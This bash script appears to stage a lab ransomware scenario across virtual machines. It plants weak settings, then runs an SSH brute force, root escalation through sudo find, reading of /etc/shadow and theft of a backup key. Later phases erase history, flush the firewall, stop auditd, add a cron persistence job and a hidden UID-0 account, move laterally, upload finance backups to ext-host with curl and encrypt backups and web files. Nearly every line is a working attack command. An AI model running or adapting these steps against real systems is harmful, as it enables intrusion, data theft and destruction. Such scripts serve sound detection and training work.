#!/usr/bin/env bash
# Scenario B: SSH brute force against web-prod01 -> misconfigured sudo (find) -> root
#              -> evasion (history, firewall, auditd) -> lateral to db-prod01 -> backup encryption (ransomware).
# Usage: ./03_attack_linux_ransomware.sh [fast]
set -uo pipefail; export COPYFILE_DISABLE=1
cd "$(dirname "$0")"
W=${1:-normal}; nap() { [ "$W" = fast ] && sleep 20 || sleep "$1"; }
log() { printf '\033[1;31m[%s] %s\033[0m\n' "$(date +%T)" "$*"; }
X() { local vm=$1; shift; multipass exec "$vm" -- sudo bash -c "$*"$'\n'true; }
SSHW='sshpass -p "Summer2026!" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR deploy@web-prod01'

log "Preparing C2 on ext-host"
./lib_c2.sh

log "Preparing victims (misconfigured sudo, web->db backup key, data)"
X az-web-prod01 'echo "deploy:Summer2026!" | chpasswd
echo "deploy ALL=(root) NOPASSWD: /usr/bin/find" > /etc/sudoers.d/90-deploy-maint; chmod 440 /etc/sudoers.d/90-deploy-maint
sed -i "s/^#\?PasswordAuthentication.*/PasswordAuthentication yes/" /etc/ssh/sshd_config; for f in /etc/ssh/sshd_config.d/*.conf; do [ -f "$f" ] && sed -i "s/^PasswordAuthentication no/PasswordAuthentication yes/" "$f"; done; systemctl reload ssh || systemctl reload sshd
mkdir -p /var/www/html/app; for i in $(seq 1 40); do echo "<?php // page $i ?>" > /var/www/html/app/page$i.php; done
cat > /var/www/html/app/config.php <<C
<?php \$db_host="db-prod01"; \$db_user="app_rw"; \$db_pass="AppRW-demo-2026"; // backups: dbadmin via /root/.ssh/id_backup
C
[ -f /root/.ssh/id_backup ] || ssh-keygen -q -t ed25519 -N "" -C backup@web-prod01 -f /root/.ssh/id_backup'
PUB=$(multipass exec az-web-prod01 -- sudo cat /root/.ssh/id_backup.pub)
X az-db-prod01 "id dbadmin >/dev/null 2>&1 || useradd -m -s /bin/bash dbadmin; echo 'dbadmin ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/90-dbadmin
install -d -o dbadmin -g dbadmin -m 700 /home/dbadmin/.ssh; grep -qF '$PUB' /home/dbadmin/.ssh/authorized_keys 2>/dev/null || echo '$PUB' >> /home/dbadmin/.ssh/authorized_keys; chown dbadmin:dbadmin /home/dbadmin/.ssh/authorized_keys
mkdir -p /srv/backups/daily /srv/backups/finance; for i in \$(seq 1 60); do echo \"INSERT INTO customers VALUES (\$i,'Demo Customer \$i','demo\$i@example.com');\" > /srv/backups/daily/customers_\$i.sql; done
for m in 01 02 03 04 05 06 07 08 09 10 11; do echo 'invoice,amount' > /srv/backups/finance/invoices_2026_\$m.csv; done"
X az-attacker 'command -v sshpass >/dev/null || (apt-get -qq update && apt-get -qq install -y sshpass >/dev/null)'

log "PHASE 1 - SSH brute force from ext-host against web-prod01 (users admin, root, deploy)"
X az-attacker 'for u in admin root ubuntu deploy; do for p in 123456 password admin qwerty letmein Welcome1 P@ssw0rd changeme Spring2026 Winter2025! Autumn2026 deploy123; do sshpass -p "$p" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=3 -o LogLevel=QUIET $u@web-prod01 true 2>/dev/null; done; done; echo done'
nap 30
log "PHASE 2 - Valid access as deploy and reconnaissance"
X az-attacker "$SSHW 'id; uname -a; cat /etc/os-release; sudo -l; find / -perm -4000 -type f 2>/dev/null; cat /var/www/html/app/config.php; cat /etc/hosts'"
nap 90
log "PHASE 3 - Tool download to /dev/shm and escalation to root via sudo find (GTFOBins)"
X az-attacker "$SSHW 'cd /dev/shm && curl -fsSL http://ext-host:8080/p/kworkerd -o kworkerd && curl -fsSL http://ext-host:8080/p/lock.py -o .k.py && chmod +x kworkerd && sudo find /dev/shm -maxdepth 0 -exec /bin/sh -c \"id; cat /etc/shadow > /dev/shm/.sh4d0w; cp /root/.ssh/id_backup /dev/shm/.ib; chmod 644 /dev/shm/.ib /dev/shm/.sh4d0w\" \;'"
nap 90
log "PHASE 4 - Defense evasion: history, firewall, audit, root persistence"
X az-attacker "$SSHW 'sudo find /dev/shm -maxdepth 0 -exec /bin/sh -c \"unset HISTFILE; rm -f /root/.bash_history /home/deploy/.bash_history; ln -sf /dev/null /home/deploy/.bash_history; iptables -F; iptables -P INPUT ACCEPT; systemctl stop auditd 2>/dev/null; (crontab -l 2>/dev/null; echo \\\"@reboot /dev/shm/kworkerd /dev/shm/.k.py /var/www/html\\\") | crontab -; useradd -o -u 0 -g 0 -M -s /bin/bash sysupd 2>/dev/null; echo sysupd:Upd4te! | chpasswd\" \;'"
nap 90
log "PHASE 5 - Lateral movement to db-prod01 with the stolen backup key"
X az-attacker "$SSHW 'ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -i /dev/shm/.ib dbadmin@db-prod01 \"id; sudo -n -l; ls -la /srv/backups; cd /dev/shm && curl -fsSL http://ext-host:8080/p/kworkerd -o kworkerd && curl -fsSL http://ext-host:8080/p/lock.py -o .k.py && chmod +x kworkerd; tar czf /dev/shm/.f.tgz /srv/backups/finance; curl -s -T /dev/shm/.f.tgz http://ext-host:8080/u/finance.tgz\"'"
nap 90
log "PHASE 6 - IMPACT: stop PostgreSQL, encrypt backups on db-prod01 and the website on web-prod01"
# (download in the same session: systemd-logind deletes the user's /dev/shm when the session closes)
DL='cd /dev/shm && curl -fsSL http://ext-host:8080/p/kworkerd -o kworkerd && curl -fsSL http://ext-host:8080/p/lock.py -o .k.py && chmod +x kworkerd'
X az-attacker "$SSHW 'ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -i /dev/shm/.ib dbadmin@db-prod01 \"$DL; sudo -n systemctl stop postgresql; sudo -n /dev/shm/kworkerd /dev/shm/.k.py /srv/backups; ls /srv/backups/daily | head -3; rm -f /dev/shm/.k.py /dev/shm/.f.tgz\"; $DL; sudo find /dev/shm -maxdepth 0 -exec /dev/shm/kworkerd /dev/shm/.k.py /var/www/html/app \\;; ls /var/www/html/app | head -3'"
log "Scenario B completed."
